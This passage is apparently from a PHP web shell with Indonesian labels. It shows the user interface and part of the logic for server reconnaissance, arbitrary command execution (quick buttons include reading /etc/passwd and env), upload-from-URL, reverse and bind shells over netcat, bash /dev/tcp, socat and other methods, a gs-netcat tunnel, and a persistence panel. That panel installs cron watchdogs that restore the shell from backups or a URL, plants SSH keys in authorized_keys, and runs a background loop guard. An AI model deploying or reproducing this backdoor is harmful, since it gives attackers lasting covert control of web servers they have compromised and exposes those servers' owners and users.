        <tr><td>Container</td><td><?php echo $i_ctn ? '<span style="color:#e3b341;">yes (docker/lxc)</span>' : 'no / unknown'; ?></td><td>Disk (dir ini)</td><td><?php echo $disk_free !== false ? h(format_size($disk_free)) . ' free / ' . h(format_size($disk_total)) : '-'; ?></td></tr>
        <tr><td>open_basedir</td><td colspan="3" style="word-break:break-all;"><?php echo h($open_basedir !== '' ? $open_basedir : '(kosong)'); ?></td></tr>
    </table>
</div>

<div class="box">
    <div class="name">PHP Functions (exec &amp; fs)</div>
    <table style="margin-top:10px;">
        <?php $i_keys = $i_fns; $i_half = (int)ceil(count($i_keys) / 3); for ($i = 0; $i < $i_half; $i++) { echo '<tr>'; for ($c = 0; $c < 3; $c++) { $k = isset($i_keys[$i + $c * $i_half]) ? $i_keys[$i + $c * $i_half] : null; if ($k === null) { echo '<td></td>'; continue; } $ok = isset($crit[$k]) ? $crit[$k] : fn_ok($k); echo '<td>' . h($k) . ': <span style="color:' . ($ok ? '#7ee787' : '#ff7b72') . ';font-weight:bold;">' . ($ok ? 'OK' : 'NO') . '</span></td>'; } echo '</tr>'; } ?>
    </table>
    <div class="hint">curl ext: <b style="color:<?php echo function_exists(F('cur')) ? '#7ee787' : '#ff7b72'; ?>;"><?php echo function_exists(F('cur')) ? 'OK' : 'NO'; ?></b></div>
</div>

<div class="box">
    <div class="name">Binaries</div>
    <table style="margin-top:10px;">
        <?php $i_bhalf = (int)ceil(count($i_bins) / 2); for ($i = 0; $i < $i_bhalf; $i++) { echo '<tr>'; for ($c = 0; $c < 2; $c++) { $k = isset($i_bins[$i + $c * $i_bhalf]) ? $i_bins[$i + $c * $i_bhalf] : null; if ($k === null) { echo '<td></td>'; continue; } $p = which_bin($k); echo '<td style="word-break:break-all;font-family:Consolas,monospace;font-size:11px;">' . h($k) . ': ' . ($p ? '<span style="color:#7ee787;">' . h($p) . '</span>' : '<span style="color:#ff7b72;">-</span>') . '</td>'; } echo '</tr>'; } ?>
    </table>
</div>

<div class="box">
    <div class="name">PHP Extensions</div>
    <div style="margin-top:10px;display:flex;flex-wrap:wrap;gap:6px;">
        <?php foreach ($i_exts as $ie): $on = @extension_loaded($ie); $ver = $on && function_exists('phpversion') ? @phpversion($ie) : false; ?>
            <span style="background:<?php echo $on ? '#1f3527' : '#3a1f24'; ?>;border:1px solid <?php echo $on ? '#355d42' : '#69323b'; ?>;color:<?php echo $on ? '#7ee787' : '#ff9da7'; ?>;padding:2px 8px;border-radius:4px;font-size:11px;"><?php echo h($ie); ?><?php echo ($ver !== false && $ver !== '') ? ' ' . h($ver) : ''; ?></span>
        <?php endforeach; ?>
    </div>
</div>

<div class="box">
    <div class="name">Limits &amp; disable_functions</div>
    <table style="margin-top:10px;">
        <?php $i_lem = ''; $i_lcount = 0; foreach ($i_limits as $lk => $lv) { if ($lk === 'open_basedir') continue; if ($i_lcount % 2 === 0) $i_lem .= '<tr>'; $i_lem .= '<td>' . h($lk) . '</td><td><b>' . h($lv === false || $lv === null || $lv === '' ? '(kosong)' : $lv) . '</b></td>'; if ($i_lcount % 2 === 1) $i_lem .= '</tr>'; $i_lcount++; } if ($i_lcount % 2 === 1) $i_lem .= '<td></td><td></td></tr>'; echo $i_lem; ?>
    </table>
    <div class="hint" style="margin-top:8px;">disabled (<?php echo h($disabled === 'none' ? '0' : count(explode(', ', $disabled))); ?>):</div>
    <pre style="background:#0a0e14;padding:8px;border-radius:6px;max-height:160px;overflow:auto;font-size:11px;color:#c9d1d9;white-space:pre-wrap;"><?php echo h($disabled); ?></pre>
</div>

<div class="box">
    <div class="name">Outbound Test</div>
    <div class="muted" style="margin-bottom:8px;">Check connections (upload URL / callback / CVE download).</div>
    <?php if (!isset($_GET['net'])): ?>
        <a class="btn btn-green" href="?tab=info&net=1&path=<?php echo urlencode($cwd_real); ?>">Test Outbound</a>
    <?php else: ?>
        <?php
        $i_net = array('1.1.1.1:443' => array('1.1.1.1', 443), '8.8.8.8:53' => array('8.8.8.8', 53), 'github.com:443' => array('github.com', 443));
        $i_res = array();
        foreach ($i_net as $lbl => $hp) {
            $st = microtime(true); $en = 0; $es = '';
            $fp = @fsockopen($hp[0], $hp[1], $en, $es, 2);
            if ($fp) { @fclose($fp); $i_res[] = array($lbl, true, round((microtime(true) - $st) * 1000) . 'ms'); }
            else { $i_res[] = array($lbl, false, 'errno ' . $en . ' ' . trim((string)$es)); }
        }
        $i_dns = @gethostbyname('github.com');
        ?>
        <table style="margin-top:8px;">
            <?php foreach ($i_res as $nr): ?>
                <tr><td style="font-family:Consolas,monospace;"><?php echo h($nr[0]); ?></td><td><?php echo $nr[1] ? '<span style="color:#7ee787;font-weight:bold;">OK</span>' : '<span style="color:#ff7b72;font-weight:bold;">GAGAL</span>'; ?></td><td class="muted"><?php echo h($nr[2]); ?></td></tr>
            <?php endforeach; ?>
            <tr><td>DNS github.com</td><td><?php echo ($i_dns && $i_dns !== 'github.com') ? '<span style="color:#7ee787;">' . h($i_dns) . '</span>' : '<span style="color:#ff7b72;">gagal resolve</span>'; ?></td><td class="muted"><?php echo ($i_dns && $i_dns !== 'github.com') ? 'ok' : 'resolver mati'; ?></td></tr>
        </table>
        <div style="margin-top:8px;"><a class="btn" href="?tab=info&path=<?php echo urlencode($cwd_real); ?>">Reset</a></div>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'upurl'): ?>
<div class="box">
    <div class="name">Upload from URL</div>
    <form method="post" style="margin-top:8px;">
        <input type="hidden" name="action" value="upload_url">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <div style="margin-bottom:8px;"><div class="muted" style="margin-bottom:4px;">URL:</div><input type="text" name="url" placeholder="https://..." autocomplete="off"></div>
        <div style="margin-bottom:8px;"><div class="muted" style="margin-bottom:4px;">Save as:</div><input type="text" name="urlname" placeholder="file.php" autocomplete="off"></div>
        <div style="margin-top:10px;"><input type="submit" class="btn btn-green" value="Fetch & Save"> <a class="btn" href="?tab=upurl&path=<?php echo urlencode($cwd_real); ?>">Reset</a></div>
    </form>
</div>
<?php endif; ?>
<?php if ($tab === 'shell'): ?>
<div class="box">
    <div class="name">Shell Manager</div>
    <div class="form-grid">
        <div>
            <div class="muted"><b>Reverse Shell</b></div>
            <form method="post" style="margin-top:8px;">
                <input type="hidden" name="shell_action" value="start_reverse">
                <select name="method" style="width:100%;margin-bottom:6px;background:#0f1117;color:#e6edf3;border:1px solid #30363d;padding:7px 28px 7px 9px;border-radius:6px;">
                    <option value="auto">Auto-detect</option>
                    <option value="python3">Python 3</option>
                    <option value="bash">Bash /dev/tcp</option>
                    <option value="nc">Netcat -e</option>
                    <option value="perl">Perl</option>
                    <option value="php">PHP</option>
                    <option value="ruby">Ruby</option>
                    <option value="socat">Socat</option>
                    <option value="node">Node.js</option>
                    <option value="powershell">PowerShell (Windows)</option>
                </select>
                <input type="text" name="lhost" placeholder="LHOST" style="margin-bottom:6px;">
                <input type="text" name="lport" placeholder="LPORT" style="margin-bottom:6px;">
                <input type="submit" class="btn btn-green" value="Start Reverse">
            </form>
        </div>
        <div>
            <div class="muted"><b>Bind Shell</b></div>
            <form method="post" style="margin-top:8px;">
                <input type="hidden" name="shell_action" value="start_bind">
                <select name="bmethod" style="width:100%;margin-bottom:6px;background:#0f1117;color:#e6edf3;border:1px solid #30363d;padding:7px 28px 7px 9px;border-radius:6px;">
                    <option value="auto">Auto-detect</option>
                    <option value="ncat">ncat -e</option>
                    <option value="nc">nc -e</option>
                    <option value="socat">Socat</option>
                    <option value="python">Python pty</option>
                </select>
                <input type="text" name="bport" placeholder="Bind port" style="margin-bottom:6px;">
                <input type="submit" class="btn btn-green" value="Start Bind">
            </form>
        </div>
    </div>
    <div style="margin-top:14px; display:flex; gap:8px; align-items:center; flex-wrap:wrap;">
        <form method="post" style="display:inline;"><input type="hidden" name="shell_action" value="stop_shell"><input type="submit" class="btn btn-red" value="Stop Shell"></form>
        <a class="btn" href="#" onclick="rctPoll();return false;">Refresh Output</a>
        <span class="muted" id="rct-status">idle</span>
    </div>
    <pre id="rct-out" class="out">(belum ada output)</pre>
</div>
<?php endif; ?>
<?php if ($tab === 'gs'): ?>
<div class="box">
    <div class="name">GSocket</div>
    <div style="display:flex; gap:8px; flex-wrap:wrap; margin-top:10px;">
        <form method="post" style="display:inline;"><input type="hidden" name="shell_action" value="gs_download"><input type="submit" class="btn" value="1. Download gs-netcat"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="shell_action" value="gs_start"><input type="submit" class="btn btn-green" value="2. Start Daemon"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="shell_action" value="gs_stop"><input type="submit" class="btn btn-red" value="Stop"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="shell_action" value="gs_rotate"><input type="submit" class="btn btn-yellow" value="Rotate Secret"></form>
        <a class="btn" href="#" onclick="gsPoll();return false;">Refresh</a>
        <span class="muted" id="gs-status">idle</span>
    </div>
    <div style="margin-top:12px;">
        <div class="muted" style="margin-bottom:4px;">Command:</div>
        <div class="gs-cmd-row"><input type="text" id="gs-cmd" readonly value=""><button type="button" class="btn" onclick="copyGsCmd()">Copy</button></div>
    </div>
    <pre id="gs-out" class="out" style="color:#79c0ff; max-height:220px;">(klik Refresh)</pre>
</div>
<?php endif; ?>
<?php if ($tab === 'cmd'): ?>
<div class="box">
    <div class="name">Command Execution</div>
    <div class="muted" style="margin-bottom:8px;">
        <?php
        $alive = array();
        foreach (array('shell_exec','exec','system','passthru','popen','proc_open') as $efo) { if (function_exists($efo) && is_callable($efo)) $alive[] = $efo; }
        ?>
        Status: <?php echo $alive ? '<span style="color:#7ee787;">' . h(implode(', ', $alive)) . '</span>' : '<span style="color:#ff7b72;">off</span>'; ?>
    </div>
    <form method="post">
        <div class="cmd-row">
            <input type="text" name="cmd" id="cmd" placeholder="Enter command..." autocomplete="off">
            <input type="submit" name="run_cmd" class="btn btn-green" value="Execute">
        </div>
        <div class="quick-cmds">
            <button type="button" class="btn" onclick="setCmd('whoami')">whoami</button>
            <button type="button" class="btn" onclick="setCmd('id')">id</button>
            <button type="button" class="btn" onclick="setCmd('uname -a')">uname -a</button>
            <button type="button" class="btn" onclick="setCmd('ls -la')">ls -la</button>
            <button type="button" class="btn" onclick="setCmd('cat /etc/passwd')">passwd</button>
            <button type="button" class="btn" onclick="setCmd('ps aux')">ps aux</button>
            <button type="button" class="btn" onclick="setCmd('df -h')">df -h</button>
            <button type="button" class="btn" onclick="setCmd('env')">env</button>
        </div>
    </form>
</div>
<?php endif; ?>
<?php if ($tab === 'putty'): ?>
<style>
.pt-term{background:#0b0e14;border:1px solid #30363d;border-radius:8px;display:flex;flex-direction:column;}
.pt-bar{display:flex;justify-content:space-between;align-items:center;gap:8px;flex-wrap:wrap;padding:6px 10px;border-bottom:1px solid #21262d;font-size:12px;}
.pt-out{flex:1;margin:0;min-height:340px;max-height:520px;overflow:auto;white-space:pre-wrap;word-break:break-all;padding:10px;color:#c9d1d9;background:#0b0e14;font-family:Consolas,"Courier New",monospace;font-size:13px;line-height:1.35;}
.pt-row{display:flex;align-items:center;gap:8px;padding:6px 10px;border-top:1px solid #21262d;background:#0b0e14;border-radius:0 0 8px 8px;}
.pt-row .pt-prompt{color:#7ee787;font-family:Consolas,"Courier New",monospace;font-size:13px;white-space:nowrap;}
.pt-row input{flex:1;background:transparent;border:0;outline:none;box-shadow:none;color:#e6edf3;font-family:Consolas,"Courier New",monospace;font-size:13px;padding:4px 0;margin:0;min-width:80px;}
.pt-row input::placeholder{color:#6e7681;}
</style>
<div class="box">
    <div class="name">PuTTY Terminal</div>
    <div class="pt-term">
        <div class="pt-bar">
            <span class="muted">Status: <span id="pt-status">idle</span> · cwd: <span id="pt-cwd-lbl"><?php echo h($cwd_real); ?></span></span>
            <span>
                <button type="button" class="btn btn-yellow" onclick="ptCtrlC();return false;">Ctrl-C</button>
                <button type="button" class="btn btn-red" onclick="ptStop();return false;">Stop</button>
                <button type="button" class="btn" onclick="ptClear();return false;">Clear</button>
            </span>
        </div>
        <pre id="pt-out" class="pt-out" onclick="ptFocus()"></pre>
        <div class="pt-row">
            <span class="pt-prompt">$</span>
            <input type="text" id="pt-in" placeholder="ketik perintah, Enter buat jalanin" autocomplete="off" spellcheck="false" onkeydown="return ptKey(event)">
            <button type="button" class="btn btn-green" onclick="ptSendLine();return false;">Run</button>
        </div>
    </div>
</div>
<?php endif; ?>
<?php if ($tab_ext === 'process'): ?>
<?php
$out = array();
$f_exec = F('ex');
@$f_exec('ps -eo pid,user,stat,etime,%cpu,%mem,args --sort=-%cpu 2>/dev/null', $out);
$header = isset($out[0]) ? $out[0] : '';
if (isset($out[0])) unset($out[0]);
$current_user = function_exists('get_current_user') ? get_current_user() : 'www-data';
$user_count = array();
foreach ($out as $line) {
    $line = trim($line);
    if (empty($line)) continue;
    $parts = preg_split('/\s+/', $line, 7);
    if (count($parts) >= 7 && isset($parts[1])) {
        $user_count[$parts[1]] = (isset($user_count[$parts[1]]) ? $user_count[$parts[1]] : 0) + 1;
    }
}
?>
<div class="box">
    <div class="name">Process Manager</div>
    <div class="muted" style="margin-bottom:10px;">
        login sebagai <b><?php echo h($current_user); ?></b>.
        Cuma bisa kill proses milik sendiri.
    </div>
    
    <div style="display:flex; gap:15px; flex-wrap:wrap; margin-bottom:10px; font-size:11px;">
        <?php foreach ($user_count as $u => $c) { ?>
            <span style="background:#1b2330; padding:4px 8px; border-radius:4px; border:1px solid #2a3140;">
                <?php echo h($u); ?>: <b style="color:#7ee787;"><?php echo $c; ?></b>
            </span>
        <?php } ?>
    </div>

    <table>
        <tr>
            <th>PID</th>
            <th>User</th>
            <th>STAT</th>
            <th>Time</th>
            <th>CPU%</th>
            <th>MEM%</th>
            <th>Command</th>
            <th>Action</th>
        </tr>
        <?php
        foreach ($out as $line) {
            $line = trim($line);
            if (empty($line)) continue;
            $parts = preg_split('/\s+/', $line, 7);
            if (count($parts) < 7) continue;
            
            list($pid, $user, $stat, $etime, $cpu, $mem, $cmd) = $parts;
            $can_kill = ($user === $current_user || $current_user === 'root');
            $row_style = $can_kill ? '' : 'opacity:0.5;';
            
            echo "<tr style='{$row_style}'>";
            echo "<td>{$pid}</td>";
            echo "<td>" . h($user) . "</td>";
            echo "<td>" . h($stat) . "</td>";
            echo "<td>" . h($etime) . "</td>";
            echo "<td>" . h($cpu) . "</td>";
            echo "<td>" . h($mem) . "</td>";
            echo "<td style='font-family:monospace;font-size:11px;max-width:400px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;' title='" . h($cmd) . "'>" . h($cmd) . "</td>";
            echo "<td>";
            if ((int)$pid > 1) {
                if ($can_kill) {
                    echo "<form method='post' style='display:inline;'>
                            <input type='hidden' name='kill_process' value='{$pid}'>
                            <input type='submit' class='btn btn-red' value='Kill' onclick=\"return confirm('Yakin matiin PID {$pid} ({$user})?');\">
                          </form>";
                } else {
                    echo "<span style='color:#8e99ab;font-size:10px;'>perlu root</span>";
                }
            }
            echo "</td>";
            echo "</tr>";
        }
        ?>
    </table>
</div>
<?php endif; ?>

<?php if ($tab_ext === 'cron'): ?>
<?php
$pst = rct_state_load($rct_state_file);
$p_back = (isset($pst['backups']) && is_array($pst['backups'])) ? $pst['backups'] : array();
$p_live = array();
foreach ($p_back as $pb) { if (@is_file($pb)) $p_live[] = $pb; }
// tab ini nggak ngeksekusi apa pun saat dibuka: semua probe jalan hanya kalau tombol Diagnostik ditekan,
// hasilnya disimpan ke .rct_state.json supaya refresh berikutnya tetap instan
$psc = (isset($pst['scan']) && is_array($pst['scan'])) ? $pst['scan'] : array();
if (isset($_POST['persist_scan'])) {
    $p_t0 = microtime(true);
    try {
        list($p_probe_o, $p_exrc_new) = rct_run('true');
        list($p_crontab_new, $p_via_new) = rct_cron_read();
        $p_daemon_new = rct_cron_daemon();
        $psc = array('t'=>time(),'exrc'=>(int)$p_exrc_new,'via'=>(string)$p_via_new,'crontab'=>(string)$p_crontab_new,'daemon'=>(string)$p_daemon_new,'ms'=>(int)round((microtime(true)-$p_t0)*1000),'err'=>'');
    } catch (Exception $p_e) {
        $psc = array('t'=>time(),'ms'=>(int)round((microtime(true)-$p_t0)*1000),'err'=>$p_e->getMessage());
    }
    $pst['scan'] = $psc;
    rct_state_save($rct_state_file, $pst);
}
$p_scanned = !empty($psc['t']);
$p_exrc = $p_scanned && isset($psc['exrc']) ? (int)$psc['exrc'] : null;
$p_cron_via = $p_scanned && isset($psc['via']) ? (string)$psc['via'] : 'belum dicek';
$p_crontab = $p_scanned && isset($psc['crontab']) ? (string)$psc['crontab'] : '';
$p_daemon = $p_scanned && isset($psc['daemon']) ? (string)$psc['daemon'] : 'belum dicek';
$p_wd = array();
foreach (preg_split("/\r\n|\n|\r/", $p_crontab) as $pl) { if (strpos($pl, 'RCT-WD') !== false && trim($pl) !== '') $p_wd[] = $pl; }
$p_kpath = isset($pst['keypath']) ? $pst['keypath'] : '';
$p_key_ok = $p_kpath !== '' && @is_file($p_kpath) && strpos((string)@file_get_contents($p_kpath), '# RCT-KEY') !== false;
$p_target = isset($pst['target']) && $pst['target'] !== '' ? $pst['target'] : __FILE__;
$p_rc_home = rct_home();
$p_default_key = ($p_rc_home !== '' ? $p_rc_home : dirname(dirname(__FILE__))) . '/.ssh/authorized_keys';
$p_user = rct_user_name();
$p_spool = rct_cron_file();
$p_probe_last = ''; $p_probe_age = -1;
if (isset($pst['probe']['file']) && @is_file($pst['probe']['file'])) {
    $p_probe_last = trim((string)@file_get_contents($pst['probe']['file']));
    $p_probe_age = time() - (int)@filemtime($pst['probe']['file']);
}
$p_loop = isset($pst['loop_pid']) ? (int)$pst['loop_pid'] : 0;
$p_loop_live = $p_loop > 1 && pid_alive($p_loop);
?>
<div class="box">
    <div class="name">Persistence &amp; Watchdog</div>
    <div style="display:flex; gap:8px; flex-wrap:wrap; margin-bottom:12px; font-size:11px;">
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">exec: <b style="color:<?php echo $p_exrc === null ? '#8e99ab' : ($p_exrc === -1 ? '#ff7b72' : '#7ee787'); ?>;"><?php echo $p_exrc === null ? '?' : ($p_exrc === -1 ? 'mati' : 'idup'); ?></b></span>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">cron read: <b style="color:<?php echo $p_cron_via === 'belum dicek' ? '#8e99ab' : ($p_cron_via === 'exec mati' ? '#e3b341' : '#7ee787'); ?>;"><?php echo h($p_cron_via); ?></b></span>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">daemon cron: <b style="color:<?php echo $p_daemon === 'belum dicek' ? '#8e99ab' : ($p_daemon === 'mati' ? '#ff7b72' : '#7ee787'); ?>;"><?php echo h($p_daemon); ?></b></span>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">user: <code><?php echo h($p_user); ?></code></span>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">spool: <code><?php echo h($p_spool !== '' ? $p_spool : 'nggak writable'); ?></code></span>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">watchdog: <?php if ($p_scanned) { ?><b style="color:<?php echo $p_wd ? '#7ee787' : '#8e99ab'; ?>;"><?php echo count($p_wd); ?></b> baris<?php } else { ?><b style="color:#8e99ab;">—</b><?php } ?></span>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">backup: <b style="color:<?php echo $p_live ? '#7ee787' : '#8e99ab'; ?>;"><?php echo count($p_live); ?></b></span>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">ssh key: <b style="color:<?php echo $p_key_ok ? '#7ee787' : '#8e99ab'; ?>;"><?php echo $p_key_ok ? 'terpasang' : 'belum'; ?></b></span>
        <?php if ($p_loop) { ?><span style="background:#1b2330; padding:4px 8px; border-radius:4px;">loop guard: <b style="color:<?php echo $p_loop_live ? '#7ee787' : '#ff7b72'; ?>;"><?php echo $p_loop_live ? 'pid ' . $p_loop : 'mati'; ?></b></span><?php } ?>
        <span style="background:#1b2330; padding:4px 8px; border-radius:4px;">target: <code><?php echo h($p_target); ?></code></span>
    </div>

    <form method="post" style="margin-bottom:12px; padding:8px 10px; border-radius:6px; background:#11161f; border:1px solid #2a3140; font-size:11px;">
        <input type="submit" name="persist_scan" value="Jalankan diagnostik" class="btn">
        <?php if ($p_scanned) { ?>
        <span class="muted" style="margin-left:8px;">terakhir <?php echo date('d/m H:i:s', (int)$psc['t']); ?> &middot; <?php echo (int)(isset($psc['ms']) ? $psc['ms'] : 0); ?> ms</span>
        <?php } else { ?>
        <span class="muted" style="margin-left:8px;">belum pernah dicek</span>
        <?php } ?>
        <div class="muted" style="margin-top:5px;">Tab ini sengaja nggak ngeksekusi apa pun waktu dibuka. Tekan tombol ini sekali; hasilnya disimpan dan dipakai terus sampai ditekan lagi.</div>
        <?php if (!empty($psc['err'])) { ?>
        <div style="margin-top:6px; color:#ff7b72;">Probe error: <code><?php echo h($psc['err']); ?></code></div>
        <?php } ?>
    </form>

    <?php if ($p_probe_age >= 0) { ?>
    <div style="margin-bottom:12px; padding:8px 10px; border-radius:6px; font-size:11px; background:<?php echo ($p_probe_age < 150) ? '#0f2a17' : '#2a1a0f'; ?>; border:1px solid <?php echo ($p_probe_age < 150) ? '#2ea043' : '#9e6a03'; ?>;">
        <b>Tes cron: <?php echo ($p_probe_age < 150) ? 'CRON JALAN' : 'CRON NGGAK NGEKSEKUSI'; ?></b>
        &middot; umur output <?php echo $p_probe_age; ?>s &middot; isi terakhir: <code><?php echo h(substr($p_probe_last, -120)); ?></code><br>
        <?php echo ($p_probe_age < 150)
            ? 'Daemon cron baca baris user ini. Kalau watchdog tetap nggak balikin file, cek backup masih ada.'
            : 'Barisnya ada di crontab tapi nggak pernah jalan — daemon mati, atau spool ditulis langsung tanpa dibaca cron. Pakai Loop guard.'; ?>
        <form method="post" style="display:inline; margin-left:6px;"><input type="hidden" name="persist_action" value="probe_remove"><input type="submit" class="btn" value="Hapus tes" style="padding:2px 8px;font-size:10px;"></form>
    </div>
    <?php } elseif (isset($pst['probe'])) { ?>
    <div style="margin-bottom:12px; padding:8px 10px; border-radius:6px; font-size:11px; background:#1b2330; border:1px solid #2a3140;">
        Tes cron terpasang, nunggu eksekusi pertama — refresh tab ini setelah 2 menit.
    </div>
    <?php } ?>

    <?php if ($p_wd) { ?>
    <div style="margin-bottom:12px;">
        <b>Cron watchdog aktif:</b>
        <pre style="background:#0a0e14;padding:8px;margin-top:4px;font-size:11px;"><?php echo h(implode("\n", $p_wd)); ?></pre>
    </div>
    <?php } ?>

    <form method="post" style="border-top:1px solid #2a3140; padding-top:12px; margin-bottom:12px;">
        <b>Pasang watchdog cron</b>
        <div class="muted" style="margin:4px 0 8px 0;font-size:11px;">Tiap interval, shell ngecek target masih ada. Kalau kehapus → restore dari backup lokal atau download dari URL.</div>
        <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
            <label style="font-size:11px;">Target <input type="text" name="p_target" value="<?php echo h($p_target); ?>" style="width:260px;font-size:11px;"></label>
            <label style="font-size:11px;">Interval
                <select name="p_interval" style="font-size:11px;">
                    <option value="5">5 menit</option>
                    <option value="10">10 menit</option>
                    <option value="15" selected>15 menit</option>
                    <option value="30">30 menit</option>
                    <option value="60">60 menit</option>
                    <option value="@reboot">@reboot</option>
                </select>
            </label>
            <label style="font-size:11px;">Sumber
                <select name="p_mode" style="font-size:11px;">
                    <option value="backup" selected>backup lokal</option>
                    <option value="both">backup + URL</option>
                    <option value="url">URL saja</option>
                </select>
            </label>
            <input type="text" name="p_url" placeholder="https://host/x.php (opsional)" style="width:240px;font-size:11px;">
            <input type="submit" name="persist_action" value="install_watchdog" class="btn btn-green" onclick="return confirm('Pasang baris cron watchdog?');">
        </div>
    </form>

    <div style="display:flex; gap:8px; flex-wrap:wrap; margin-bottom:14px;">
        <form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="make_backups"><input type="submit" class="btn" value="Buat backup sekarang"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="restore_now"><input type="submit" class="btn btn-yellow" value="Restore dari backup"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="remove_watchdog"><input type="submit" class="btn" value="Hapus cron watchdog"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="remove_backups"><input type="submit" class="btn btn-red" value="Hapus semua backup" onclick="return confirm('Hapus semua file backup?');"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="remove_all"><input type="submit" class="btn btn-red" value="Remove ALL hook" onclick="return confirm('Hapus cron watchdog + backup + key RCT? Ini beneran bersihin semua.');"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="test_cron"><input type="submit" class="btn btn-green" value="Tes cron (1 menit)"></form>
        <form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="loop_guard"><input type="submit" class="btn btn-yellow" value="Loop guard (tanpa cron)" onclick="return confirm('Jalankan loop pengawal di background? Butuh exec.');"></form>
        <?php if ($p_loop) { ?><form method="post" style="display:inline;"><input type="hidden" name="persist_action" value="stop_loop"><input type="submit" class="btn btn-red" value="Stop loop guard"></form><?php } ?>
    </div>

    <?php if ($p_live) { ?>
    <div style="margin-bottom:14px;">
        <b>Backup lokal:</b>
        <pre style="background:#0a0e14;padding:8px;margin-top:4px;font-size:11px;"><?php echo h(implode("\n", $p_live)); ?></pre>
    </div>
    <?php } ?>

    <form method="post" style="border-top:1px solid #2a3140; padding-top:12px;">
        <b>SSH key (nggak butuh exec/cron)</b>
        <div class="muted" style="margin:4px 0 8px 0;font-size:11px;">Append ke authorized_keys dengan marker <code># RCT-KEY</code>. Channel ini selamat walau webroot di-restore.</div>
        <input type="text" name="p_key" placeholder="ssh-ed25519 AAAA... olivia@pwn" style="width:100%;font-size:11px;margin-bottom:6px;">
        <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
            <input type="text" name="p_keypath" value="<?php echo h($p_kpath !== '' ? $p_kpath : $p_default_key); ?>" style="width:320px;font-size:11px;">
            <input type="submit" name="persist_action" value="install_key" class="btn btn-green" formnovalidate>
            <input type="submit" name="persist_action" value="remove_keys" class="btn btn-red">
        </div>
    </form>
</div>

<div class="box">
    <div class="name">Cron &amp; Timer di Host</div>
    <div style="margin-bottom:12px;">
        <b>Crontab user saat ini:</b>
        <pre style="background:#0a0e14;padding:8px;margin-top:4px;font-size:11px;"><?php echo h($p_crontab !== '' ? $p_crontab : ($p_scanned ? '(kosong — dibaca via ' . $p_cron_via . ')' : 'belum dicek — tekan Diagnostik di atas')); ?></pre>
    </div>
</div>
<?php endif; ?>
<?php 
if ($view != '' && @is_file($view)) { ?>
    
    <!-- HALAMAN VIEW -->
    <div class="box">
        <div class="name">View File: <?php echo h($view); ?></div>
        <div class="muted" style="margin:8px 0 12px 0;">Size: <?php echo h(format_size(@filesize($view))); ?> | Perm: <?php echo h(perms($view)); ?></div>
        <?php if (is_image_file($view)) { ?>
            <div style="margin-top:12px;"><img src="?img=<?php echo urlencode($view); ?>" style="max-width:100%; border-radius:8px;" alt=""></div>
        <?php } else { ?>
            <pre><?php echo h(@file_get_contents($view)); ?></pre>
        <?php } ?>
        <div style="margin-top:12px;">
            <a class="btn" href="?path=<?php echo urlencode(dirname($view)); ?>">Back</a>
            <a class="btn btn-green" href="?edit=<?php echo urlencode($view); ?>">Edit</a>
            <a class="btn btn-yellow" href="?download=<?php echo urlencode($view); ?>">Download</a>
        </div>
    </div>

<?php } elseif ($edit != '' && @is_file($edit)) { ?>
    
    <!-- HALAMAN EDIT -->
    <div class="box">
        <div class="name">Edit File: <?php echo h($edit); ?></div>
        <form method="post">
            <input type="hidden" name="action" value="save_file">
            <input type="hidden" name="path" value="<?php echo h(dirname($edit)); ?>">
            <input type="hidden" name="file" value="<?php echo h($edit); ?>">
            <textarea name="content" data-lenis-prevent="true" style="height:450px; overflow:auto;"><?php echo h(@file_get_contents($edit)); ?></textarea>
            <div style="margin-top:12px;">
                <input type="submit" class="btn btn-green" value="Save File">
                <a class="btn" href="?view=<?php echo urlencode($edit); ?>">View</a>
                <a class="btn" href="?path=<?php echo urlencode(dirname($edit)); ?>">Back</a>
            </div>
        </form>
    </div>

<?php } elseif ($action_page != '' && $target_file != '' && @file_exists($target_file)) { 
    $target_name = basename($target_file);
    $target_perm = perms($target_file);
    $target_mtime = date('Y-m-d H:i:s', @filemtime($target_file));
?>

    <div class="box">
        <div class="name"><?php echo strtoupper($action_page); ?>: <?php echo h($target_name); ?></div>
        <div class="muted" style="margin:8px 0 12px 0;">
            Path: <?php echo h($target_file); ?><br>
            Perm: <?php echo h($target_perm); ?> | Modified: <?php echo h($target_mtime); ?>
        </div>

        <form method="post" style="max-width: 500px;">
            <input type="hidden" name="action" value="<?php echo h($action_page); ?>">
            <input type="hidden" name="path" value="<?php echo h(dirname($target_file)); ?>">
            <input type="hidden" name="target" value="<?php echo h($target_file); ?>">

            <?php if ($action_page === 'rename'): ?>
                <div style="margin-bottom:8px;">
                    <div class="muted" style="margin-bottom:4px;">Nama Baru:</div>
                    <input type="text" name="new" value="<?php echo h($target_name); ?>" required>
                </div>
                <input type="hidden" name="old" value="<?php echo h($target_file); ?>">
                <input type="submit" class="btn btn-green" value="Simpan Nama">

            <?php elseif ($action_page === 'chmod'): ?>
                <div style="margin-bottom:8px;">
                    <div class="muted" style="margin-bottom:4px;">Mode (Octal):</div>
                    <input type="text" name="mode" value="<?php echo h($target_perm); ?>" placeholder="(mis: 0644)" required>
                </div>
                <input type="submit" class="btn btn-green" value="Simpan Chmod">

            <?php elseif ($action_page === 'touch'): ?>
                <div style="margin-bottom:8px;">
